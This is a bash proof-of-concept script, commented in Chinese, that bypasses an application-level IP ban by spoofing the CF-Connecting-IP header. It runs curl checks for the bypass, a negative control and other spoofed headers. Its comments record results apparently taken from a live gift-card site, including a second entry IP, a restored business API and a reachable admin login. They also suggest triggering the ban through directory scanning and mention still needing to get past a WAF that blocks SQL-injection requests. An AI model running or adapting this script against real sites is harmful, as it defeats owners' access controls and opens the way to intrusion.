#!/usr/bin/env bash
# CF-Connecting-IP 信任导致按 IP 封禁/访问控制绕过 —— 四步对照复现
#
# 原理：站点未部署在 Cloudflare 后，应用代码却取 CF-Connecting-IP 当"真实客户端 IP"，
#       并用它做封禁/限速/风控/IP 白名单判定 → 该头完全客户端可控，任意填值即换身份。
#
# 前置：
#   1) 目标动态路由存在按 IP 的应用层封禁/门禁（不带头基线 403，body 形如 "Access denied." 15B；
#      响应带 set-cookie 会话说明 PHP 已执行后才拒绝 —— 应用层判定而非网络/CDN 层）；
#   2) 无需任何认证；需能直连 443（SNI=目标域名）。务必 --noproxy '*'，否则基线出口变成代理 IP。
#
# 判据（四步全过才坐实，防误报）：
#   ① 基线：无头 → 403 15B
#   ② 绕过：头=任一未封禁 IP → 200 正常业务页（本次实测 178432B，title=All Gift Cards ...）
#   ③ 阴性对照：头=已知被封 IP → 仍 403（证明头值确实被当客户端 IP，排除"头名本身触发放行"）
#   ④ 其他伪造头（XFF/X-Real-IP/True-Client-IP/X-Originating-IP）→ 仍 403（只有 CF-Connecting-IP 被信任）

TARGET="${1:-https://TARGET.example}"   # 换成目标域名
PAGE="${2:-/gift-cards}"                # 任一动态路由（PHP 执行后才判定；静态资源不作数）
BANNED_IP="${3:-203.0.113.99}"          # 换成本次任务已确认被封的出口 IP

echo "== ① 基线（应 403 15B Access denied.）=="
curl -sk --noproxy '*' "$TARGET$PAGE" -o - -w '\n[%{http_code} %{size_download}B]\n' | tail -c 120

echo "== ② 绕过：头=8.8.8.8（应 200 正常页）=="
curl -sk --noproxy '*' -H 'CF-Connecting-IP: 8.8.8.8' "$TARGET$PAGE" \
  -o - -w '[%{http_code} %{size_download}B]\n' | grep -io '<title>[^<]*' | head -1

echo "== ②' 头=127.0.0.1 也应 200 =="
curl -sk --noproxy '*' -o /dev/null -w '[%{http_code} %{size_download}B]\n' \
  -H 'CF-Connecting-IP: 127.0.0.1' "$TARGET$PAGE"

echo "== ③ 阴性对照：头=已知被封 IP（应仍 403）=="
curl -sk --noproxy '*' -o /dev/null -w '[%{http_code} %{size_download}B]\n' \
  -H "CF-Connecting-IP: $BANNED_IP" "$TARGET$PAGE"

echo "== ④ 其他伪造头应无效（均应 403）=="
for h in "X-Forwarded-For: 8.8.8.8" "X-Real-IP: 8.8.8.8" "True-Client-IP: 8.8.8.8" "X-Originating-IP: 8.8.8.8"; do
  printf '%-34s ' "$h"
  curl -sk --noproxy '*' -o /dev/null -w '[%{http_code} %{size_download}B]\n' -H "$h" "$TARGET$PAGE"
done

# 多入口同后端时（本次第二入口 185.246.188.8）：
#   curl -sk --noproxy '*' --resolve <域名>:443:<入口2IP> -H 'CF-Connecting-IP: 8.8.8.8' \
#     "https://<域名>$PAGE" -o /dev/null -w '[%{http_code} %{size_download}B]\n'
#   实测 200 178432B 与主站同 title 同长度 → 两入口共享同一应用层封禁，一处绕过处处通。
# 绕过成立后的顺手确认（本次实测）：
#   GET /api/sell.php?a=bootstrap  → 200 23271B JSON（业务 API 恢复）
#   GET /admin/                    → 302 /login.php?next=%2Fadmin%2F（后台入口可达）
#
# 常见失败原因：
#   - ① 基线本来 200：目标没封你当前出口，先触发封禁（扫目录/高频请求）再测；
#   - ② 仍 403：应用信任的是别的头（True-Client-IP 等）或取 XFF 某一段 —— 按④思路逐头换值试；
#   - ③ 也 200：403 与 IP 无关（UA/指纹/路径规则），不是 IP 封禁，别误报成"IP 封禁绕过"；
#   - 响应 17B "Request blocked."：WAF 签名拦截，与本头无关（本次带该头的 SQLi 特征 GET 仍被拦），需另绕形态；
#   - 忘了 --noproxy '*'：出口是本机代理 IP，基线/绕过都对不上。